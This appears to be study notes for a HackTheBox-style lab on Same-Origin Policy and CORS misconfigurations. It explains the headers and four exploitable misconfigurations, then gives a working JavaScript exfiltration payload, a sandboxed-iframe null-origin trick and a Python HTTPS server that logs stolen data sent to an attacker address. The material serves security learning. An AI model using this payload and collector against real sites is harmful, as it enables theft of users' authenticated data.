# Same-Origin Policy & CORS

Origin = scheme + host + port. The Same-Origin Policy (SOP) stops JavaScript on one origin from reading responses from another. The cross-origin request is still **sent** (with cookies, depending on SameSite), only the response is withheld, which is why CSRF is still possible. Exceptions: `img`, `script`, `video`, etc. can be loaded cross-origin.

CORS defines SOP exceptions via response headers:

```
Access-Control-Allow-Origin        (ACAO)  trusted origin, or * (no credentials)
Access-Control-Allow-Credentials   (ACAC)  true -> allow cookies/Authorization
Access-Control-Allow-Methods       (ACAM)  methods allowed (preflight)
Access-Control-Allow-Headers       (ACAH)  headers allowed (preflight)
Access-Control-Expose-Headers      (ACEH)
Access-Control-Max-Age             (ACMA)  preflight cache
```

Simple request (GET/HEAD, or POST with `application/x-www-form-urlencoded` / `multipart/form-data` / `text/plain`, no custom headers) is sent directly. Anything else triggers a **preflight** `OPTIONS` first, so preflighted requests cannot be used for CSRF. `*` cannot be combined with `ACAC: true`.

---

## Misconfigurations

All of the credentialed attacks below usually need `SameSite=None` on the session cookie (so everything in the lab is HTTPS).

### Arbitrary origin reflection
App reflects the request `Origin` into `ACAO` and sets `ACAC: true`. Test: send `Origin: thisdoesnotexist.whatever.htb`, check it comes back in `ACAO`. Exploit from any origin.

### Improper origin whitelist
App checks a prefix/suffix instead of the exact origin (e.g. "ends with `cors-misconfigs.htb`"). Host the payload on `attackercors-misconfigs.htb` (ends with the trusted string).

### Trusted null origin
`ACAO: null` is trusted. Force a null origin with a sandboxed iframe:

```html
<iframe sandbox="allow-scripts allow-top-navigation allow-forms"
  src="data:text/html,<script> /* exfil payload here */ </script>"></iframe>
```

### Local network (no credentials)
Internal API with no auth and `ACAO: *`. A victim inside that network loads the payload; drop `withCredentials` and exfiltrate. Can be extended to scan internal IP/port combinations.

---

## Exfiltration Payload

```html
<script>
  var xhr = new XMLHttpRequest();
  xhr.open('GET', 'https://cors-misconfigs.htb/data.php', true);
  xhr.withCredentials = true;                              // drop this for no-auth targets
  xhr.onload = () => {
    var exfil = new XMLHttpRequest();
    exfil.open('POST', 'https://10.10.14.144:4443/log', true);
    exfil.setRequestHeader('Content-Type', 'application/json');
    exfil.send(JSON.stringify({data: btoa(xhr.responseText)}));
  };
  xhr.send();
</script>
```

GET-exfil variant (`location = 'https://ATTACKER:4443/log?data=' + btoa(...)`) is worse OPSEC (visible redirect) and length-limited. Prefer the background POST.

---

## Exfiltration / Exploit Server

```sh
openssl req -new -x509 -keyout server.pem -out server.pem -days 365 -nodes
```

```python
from http import server
import ssl

class H(server.SimpleHTTPRequestHandler):
    def do_OPTIONS(self):                          # answer CORS preflight
        self.send_response(200)
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "GET, POST, OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "Content-Type")
        self.end_headers()
    def do_GET(self):
        super().do_GET()
    def do_POST(self):
        body = self.rfile.read(int(self.headers.get('Content-Length', 0)))
        if body:
            self.log_message("[i] POST body: %s", body.decode("utf-8", "replace"))
        self.send_response(200); self.end_headers()

httpd = server.HTTPServer(('0.0.0.0', 4443), H)
ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
ctx.load_cert_chain(certfile='./server.pem')
httpd.socket = ctx.wrap_socket(httpd.socket, server_side=True)
httpd.serve_forever()
```

Decode exfiltrated data: `echo -n '<b64>' | base64 -d`.
